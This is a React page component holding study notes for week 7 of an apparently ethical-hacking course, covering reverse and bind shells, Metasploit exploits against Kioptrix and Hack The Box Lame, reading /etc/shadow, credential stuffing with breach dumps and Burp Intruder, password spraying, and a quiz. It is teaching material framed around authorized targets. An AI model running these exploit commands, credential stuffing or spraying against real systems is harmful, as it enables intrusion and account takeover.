import Callout from "@/components/Callout";
import CodeBlock from "@/components/CodeBlock";
import Quiz from "@/components/Quiz";
import Sidebar from "@/components/Sidebar";
import TermCard from "@/components/TermCard";
import TopNav from "@/components/TopNav";
import VideoSection from "@/components/VideoSection";

const sidebarLinks = [
  { id: "overview", label: "Week 7 Overview" },
  { id: "housekeeping", label: "Housekeeping & Roadmap" },
  { id: "shells", label: "Shell Types: Reverse vs Bind" },
  { id: "payloads", label: "Staged vs Non-Staged" },
  { id: "bind-demo", label: "Bind Shell Demo (netcat)" },
  { id: "openfuck", label: "Exploit 1: Kioptrix + openfuck" },
  { id: "samba", label: "Exploit 2: Metasploit + Samba" },
  { id: "htb-lame", label: "HTB: Lame (full box)" },
  { id: "nothing", label: "When Nothing Is Exploitable" },
  { id: "breachparse", label: "Credential Stuffing + breachparse" },
  { id: "burp", label: "Burp Intruder Walkthrough" },
  { id: "spraying", label: "Password Spraying" },
  { id: "ama", label: "AMA Highlights" },
  { id: "quiz", label: "Quiz" },
];

const quizQuestions = [
  {
    q: "In a reverse shell, who connects to whom?",
    options: [
      "The attacker connects to a port open on the target",
      "The target connects back to a listener on the attacker's machine",
      "Both machines connect to a third server",
    ],
    answer: 1,
  },
  {
    q: "When is a bind shell often easier than a reverse shell?",
    options: [
      "When the target is on the same LAN",
      "When the attacker is behind a router/NAT and can't easily port-forward",
      "When the target has no open ports",
    ],
    answer: 1,
  },
  {
    q: "Staged vs non-staged payloads — which is bigger and sent all at once?",
    options: ["Staged", "Non-staged", "They are identical"],
    answer: 1,
  },
  {
    q: "In Metasploit payload names, forward slashes (/) vs underscores (_) indicate…",
    options: [
      "Staged vs non-staged payloads",
      "Linux vs Windows payloads",
      "TCP vs UDP payloads",
    ],
    answer: 0,
  },
  {
    q: "The openfuck exploit targets…",
    options: [
      "Apache mod_ssl/OpenSSL < 2.8.7 (e.g. Apache 1.3.20 on Red Hat 7.2)",
      "Samba 3.0.20 username map script",
      "vsftpd 2.3.4 backdoor",
    ],
    answer: 0,
  },
  {
    q: "The Samba 'username map script' module gives…",
    options: [
      "Authenticated access only",
      "Unauthenticated RCE via shell metacharacters in the username field",
      "Only a denial of service",
    ],
    answer: 1,
  },
  {
    q: "Credential stuffing means…",
    options: [
      "Guessing one common password across many users",
      "Injecting breached username/password pairs into login forms hoping they still work",
      "Cracking password hashes offline",
    ],
    answer: 1,
  },
  {
    q: "A Burp Intruder 'pitchfork' attack is used for…",
    options: [
      "One password tried against many users",
      "Many username/password pairs fired together (credential stuffing)",
      "Fuzzing random positions in a request",
    ],
    answer: 1,
  },
  {
    q: "Password spraying uses a Burp attack type called…",
    options: ["Battering ram", "Pitchfork", "Sniper"],
    answer: 2,
  },
  {
    q: "If you exploit a machine during a real pentest, you should…",
    options: [
      "Keep exploiting silently until the report is due",
      "Stop and alert the client/PM immediately, then continue only as instructed",
      "Delete the logs first",
    ],
    answer: 1,
  },
];

const bullets =
  "list-disc space-y-1.5 pl-5 text-sm leading-relaxed text-slate-300";

export default function PartSeven() {
  return (
    <div className="min-h-screen bg-bg">
      <TopNav subtitle="Part 7 · Shells, Payloads & Exploitation" />

      <div className="mx-auto flex max-w-7xl gap-10 px-4 py-10 md:px-8">
        <Sidebar links={sidebarLinks} />

        <main className="min-w-0 flex-1 max-w-3xl">
          {/* ============ OVERVIEW ============ */}
          <section id="overview" className="scroll-mt-24 mb-10">
            <p className="mb-3 inline-block rounded-full border border-accent/30 bg-accent/10 px-3 py-1 text-xs font-semibold text-accent">
              Part 7 · Study Notes
            </p>
            <h1 className="text-3xl md:text-4xl font-extrabold tracking-tight text-white">
              Shells, <span className="gradient-text">Payloads</span> &amp;
              Exploitation
            </h1>
            <p className="mt-4 max-w-2xl text-slate-300">
              Week 7 moves from <em>looking</em> to <em>breaking in</em>:
              shell types, payload types, live Metasploit exploits, a full HTB
              box, and what to do when nothing is exploitable.
            </p>
            <Callout variant="ethics" title="Authorized targets only">
              Practice targets only — Kioptrix VMs and Hack The Box. On a real
              engagement, the moment you get a shell you{" "}
              <strong>stop and alert</strong> the client/PM.
            </Callout>
          </section>

          {/* ============ HOUSEKEEPING ============ */}
          <VideoSection id="housekeeping" title="Housekeeping & What's Next">
            <ul className={bullets}>
              <li>Course recap: you now have the full methodology to exploit a machine on an external network.</li>
              <li>Remaining work is on you: enumeration, research, picking the right tools.</li>
              <li>Practice now: easy Hack The Box + VulnHub boxes — insta-win roots already.</li>
              <li>No traditional CTF-style privesc — not realistic.</li>
              <li>Next: build an <strong>Active Directory lab</strong> — Windows Server 2016 + Windows 7 victim + Kali attacker.</li>
              <li>Set up AD vulns → exploit from inside → then patch them (blue-team side) so you can explain fixes to defenders.</li>
            </ul>
          </VideoSection>

          {/* ============ SHELLS ============ */}
          <VideoSection id="shells" title="Shell Types: Reverse vs Bind">
            <div className="grid gap-3 sm:grid-cols-2">
              <TermCard
                term="Reverse shell"
                pro="Most common"
                kid="Victim connects back to a listener on your machine."
                example="You: nc -lvnp 4444 — victim shellcode dials out to you:4444"
              />
              <TermCard
                term="Bind shell"
                pro="The opposite"
                kid="Exploit opens a malicious port ON the target; you connect directly."
                example="Target listens on 4445 — you run: nc <target-ip> 4445"
              />
            </div>
            <ul className={`${bullets} mt-4`}>
              <li><strong>nc</strong> = port listener or connector, depending on flags.</li>
              <li>Bind wins when you're behind NAT/router — no port-forward needed.</li>
              <li>Reverse sometimes just doesn&apos;t work → try bind.</li>
              <li>Listener ports: 4444 is classic but flagged — use 443 or 80 to blend in.</li>
              <li>Memorize the syntax — used constantly in CTF/OSCP.</li>
            </ul>
          </VideoSection>

          {/* ============ PAYLOADS ============ */}
          <VideoSection id="payloads" title="Staged vs Non-Staged Payloads">
            <ul className={bullets}>
              <li><strong>Non-staged:</strong> entire shellcode sent at once — bigger, can fail due to size.</li>
              <li><strong>Staged:</strong> payload sent in stages — smaller pieces, sometimes less stable.</li>
              <li>msf naming tells you which: <code className="text-accent">/</code> = staged, <code className="text-accent">_</code> = non-staged.</li>
            </ul>
            <CodeBlock
              label="msfvenom naming"
              code={`# STAGED:      windows/x64/meterpreter/reverse_tcp\n# NON-STAGED:  windows/x86/shell_reverse_tcp`}
            />
          </VideoSection>

          {/* ============ BIND DEMO ============ */}
          <VideoSection id="bind-demo" title="Bind Shell Demo with netcat">
            <CodeBlock
              label="Attacker connects to bind shell"
              code={`nc <victim-ip> 4445   # connect\nwhoami                  # verify shell\npwd                     # see where you landed\nhostname                # confirm the box`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Victim&apos;s shellcode had opened port 4445 → attacker connected → root shell.</li>
              <li>Reverse-shell listener syntax: <code className="text-accent">nc -lvnp 4444</code>.</li>
            </ul>
          </VideoSection>

          {/* ============ OPENFUCK ============ */}
          <VideoSection id="openfuck" title="Exploit 1: Kioptrix L1 — Apache mod_ssl (openfuck)">
            <ul className={bullets}>
              <li><strong>Target finding:</strong> Apache 1.3.20 + mod_ssl/OpenSSL &lt; 2.8.7 on Red Hat 7.2.</li>
              <li>Google &quot;Apache 1.3.20 exploit&quot; → Exploit-DB → openfuck (openluck repo).</li>
              <li>Two offsets listed (1 and 2) for different builds — try in order; 0x6b worked.</li>
            </ul>
            <CodeBlock
              label="Build & run"
              code={`mkdir kio2 && cd kio2\ngit clone <openfuck repo>\ncd openluck\nsudo apt install libssl-dev\ngcc -o open openfuck.c -lcrypto   # compile\n./open <kioptrix-ip> 0x6b 40 -c 40   # → root shell`}
            />
            <ul className={`${bullets} mt-4`}>
              <li><code>whoami</code> → root; <code>pwd</code> → landed in /tmp.</li>
              <li>Networking recon: <code>arp -a</code>, <code>route</code>, <code>netstat</code> — look for dual-homed NICs / new subnets.</li>
              <li><code>sudo -l</code> if commands are missing.</li>
              <li><strong>Crown jewels:</strong> <code>cat /etc/passwd</code> + <code>cat /etc/shadow</code> → dump all hashes (root, john, harold…).</li>
              <li>Combine with <code>unshadow</code>, crack via John the Ripper or Hashcat.</li>
            </ul>
          </VideoSection>

          {/* ============ SAMBA ============ */}
          <VideoSection id="samba" title="Exploit 2: Metasploit — Samba trans2open">
            <CodeBlock
              label="msfconsole — version check"
              code={`msfconsole\nsearch smb_version\nuse auxiliary/scanner/smb/smb_version\nset RHOSTS 192.168.20.130\nrun   # → Samba 2.2.1a`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Google Samba version + &quot;exploit&quot; → trans2open: buffer overflow in Samba 2.2.1–2.2.8 on x86 Linux w/o non-exec stack — matches Red Hat 7.2.</li>
              <li>Module types recap: <code className="text-accent">auxiliary</code> (scan/info), <code className="text-accent">exploit</code>, <code className="text-accent">post</code>.</li>
              <li>Always run <code>info</code> before firing — verify OS/version/conditions.</li>
            </ul>
            <CodeBlock
              label="msfconsole — exploit"
              code={`use exploit/linux/samba/trans2open\nset RHOSTS 192.168.20.130\nrun`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Session opened then <strong>died instantly</strong> → payload problem.</li>
              <li>Switched staged → non-staged: <code className="text-accent">linux/x86/shell/reverse_tcp</code> → root shell.</li>
              <li><strong>Gotcha:</strong> setting a new payload can wipe other options — re-check <code>options</code>.</li>
              <li>Other Kioptrix findings to report: default web page, header disclosure, 404 disclosure, weak ciphers.</li>
              <li>Real pentest rule: successful exploit = <strong>stop &amp; alert client/PM</strong> immediately.</li>
            </ul>
          </VideoSection>

          {/* ============ HTB LAME ============ */}
          <VideoSection id="htb-lame" title="Hack The Box: Lame (boot-to-root)">
            <ul className={bullets}>
              <li>Connect OpenVPN → target <code className="text-accent">10.10.10.3</code>.</li>
              <li>Open ports: <strong>21 FTP</strong> (anonymous login), <strong>22 SSH</strong>, <strong>139/445 SMB</strong>, <strong>3632</strong> (unusual).</li>
            </ul>
            <ul className={`${bullets} mt-4`}>
              <li><strong>FTP:</strong> anonymous/anonymous works; dir empty but PUT (upload) allowed — a finding, but useless without a way to execute the file.</li>
              <li><strong>vsftpd 2.3.4:</strong> famous backdoor RCE — patched here; still worth one try (&quot;spray and pray&quot;).</li>
              <li><strong>SSH:</strong> on a real pentest, try brute-force to test their detections/lockouts.</li>
              <li><strong>SMB 3.0.20:</strong> Google version + exploit → Rapid7 <code className="text-accent">usermap_script</code> module — unauth RCE via shell metacharacters in username (Samba 3.0.20–3.0.25 RC3).</li>
            </ul>
            <CodeBlock
              label="msfconsole"
              code={`search usermap   # (good notes would've found it faster)\nuse exploit/linux/samba/usermap_script\nset RHOSTS 10.10.10.3\nrun   # → root shell on 'lame'`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Post-ex: whoami → root, hostname → lame, <code>cat /etc/shadow</code>, arp/route/netstat, hunt for interesting files.</li>
              <li>Be as meticulous inside as outside — enumeration never stops.</li>
            </ul>
          </VideoSection>

          {/* ============ NOTHING ============ */}
          <VideoSection id="nothing" title="When There's Nothing to Exploit">
            <ul className={bullets}>
              <li>External pentests often <strong>forbid social engineering</strong> — scope is limited on purpose.</li>
              <li>Humans are the weakest link — attack them without touching them.</li>
              <li>Go-to techniques: <strong>credential stuffing</strong> and <strong>password spraying</strong>.</li>
            </ul>
            <div className="mt-4 grid gap-3 sm:grid-cols-2">
              <TermCard
                term="Credential stuffing"
                kid="Fire breached user:pass pairs at the target's own login — people reuse passwords."
                example="joe:password123 from a LinkedIn breach → try on client portal"
              />
              <TermCard
                term="Password spraying"
                kid="One common password sprayed across MANY usernames — dodges per-account lockouts."
                example="Winter2019! tried against every @company.com account"
              />
            </div>
          </VideoSection>

          {/* ============ BREACHPARSE ============ */}
          <VideoSection id="breachparse" title="breachparse — Mining Breach Data">
            <ul className={bullets}>
              <li>Searches a ~1.4 billion cleartext password compilation (~44 GB torrent, download once).</li>
              <li>Version 3 lets you point it at your own breach-data location.</li>
            </ul>
            <CodeBlock
              label="Usage"
              code={`./breachparse @tesla.com tesla.txt`}
            />
            <ul className={`${bullets} mt-4`}>
              <li>Outputs: <code>master.txt</code> (user:pass), <code>users.txt</code>, <code>passwords.txt</code> — pre-split, no awk needed. Has a progress bar.</li>
              <li>Reveals <strong>username patterns</strong> (first.last@, first@, first-initial+last@).</li>
              <li>Reveals <strong>password patterns &amp; lazy rotation</strong> — e.g. same password with case rotated → tiny keyspace to brute.</li>
              <li>Flags <strong>repeat offenders</strong> across breaches.</li>
              <li><strong>Advanced:</strong> re-hash a unique password into 4–5 hash formats → run through hash-correlation sites (unhashed.com) → ties it to OTHER emails/accounts. Or search the raw string (no @domain) in the dump.</li>
              <li>How the instructor got in with literally nothing else to work with.</li>
            </ul>
          </VideoSection>

          {/* ============ BURP ============ */}
          <VideoSection id="burp" title="Burp Intruder — Credential Stuffing Demo">
            <ul className={bullets}>
              <li>Target: Tesla SSO login — public bug bounty = authorized scope.</li>
              <li>Proxy setup: FoxyProxy, or manual → Firefox Settings → Network Proxy → <code className="text-accent">127.0.0.1:8080</code>.</li>
              <li>First visit needs Burp&apos;s CA cert — go to <code className="text-accent">http://burp</code> and import it, else SSL errors.</li>
              <li>Intercept ON → capture the login POST (email + password + CSRF token + cookies) → Send to Intruder.</li>
              <li>Mark § only on email + password → Attack type: <strong>Pitchfork</strong> (pairs fire together).</li>
              <li>Payload set 1 = emails list, set 2 = passwords list → Start attack.</li>
              <li>Watch <strong>response length</strong>: rejects ~8500–8600 bytes; outliers stand out.</li>
              <li>Tesla showed generic &quot;cannot sign in&quot; → <strong>no username enumeration</strong> (good defense).</li>
              <li><strong>Pro tip:</strong> set Grep Match on the known rejection string → Burp flags interesting responses automatically.</li>
            </ul>
          </VideoSection>

          {/* ============ SPRAYING ============ */}
          <VideoSection id="spraying" title="Password Spraying">
            <ul className={bullets}>
              <li>When stuffing fails but usernames are known/valid → <strong>spray and pray</strong>.</li>
              <li>Burp: mark § on email ONLY → hardcode one password → Attack type: <strong>Sniper</strong>.</li>
              <li>Common passwords to try: Winter2019!, Spring2019!, Password1, &lt;Company&gt;123.</li>
              <li>Works best with no lockout/rate-limit protections.</li>
              <li>Observed live: ~11 requests OK → responses dropped ~6500 bytes for a minute → <strong>rate limiting / temp IP block</strong> → recovered.</li>
              <li>Spray slowly — fast spraying trips WAFs and lockouts.</li>
              <li>Same technique used to breach a VPN in the Carolina Con talk.</li>
            </ul>
          </VideoSection>

          {/* ============ AMA ============ */}
          <VideoSection id="ama" title="AMA Highlights">
            <ul className={bullets}>
              <li><strong>Synack</strong> (private bug bounty): resume → written assessment → practical → interview → background check. One assessment per type (web, host, mobile, hardware…).</li>
              <li><strong>Notes:</strong> Keep app — chapter → subchapter → sub-subchapter → exercises → machines. CherryTree is the alternative.</li>
              <li><strong>Training:</strong> INE Web Penetration Testing Extreme + HTB Offshore for advanced AD.</li>
              <li><strong>Practice:</strong> less CTF, more real-world (Synack/HTB) — realistic and can pay. Likes wireless (won the wireless CTF).</li>
            </ul>
          </VideoSection>

          {/* ============ QUIZ ============ */}
          <section id="quiz" className="scroll-mt-24">
            <h2 className="mb-6 text-2xl font-bold text-white">
              Week 7 <span className="gradient-text">Quiz</span>
            </h2>
            <Quiz questions={quizQuestions} />
          </section>
        </main>
      </div>
    </div>
  );
}
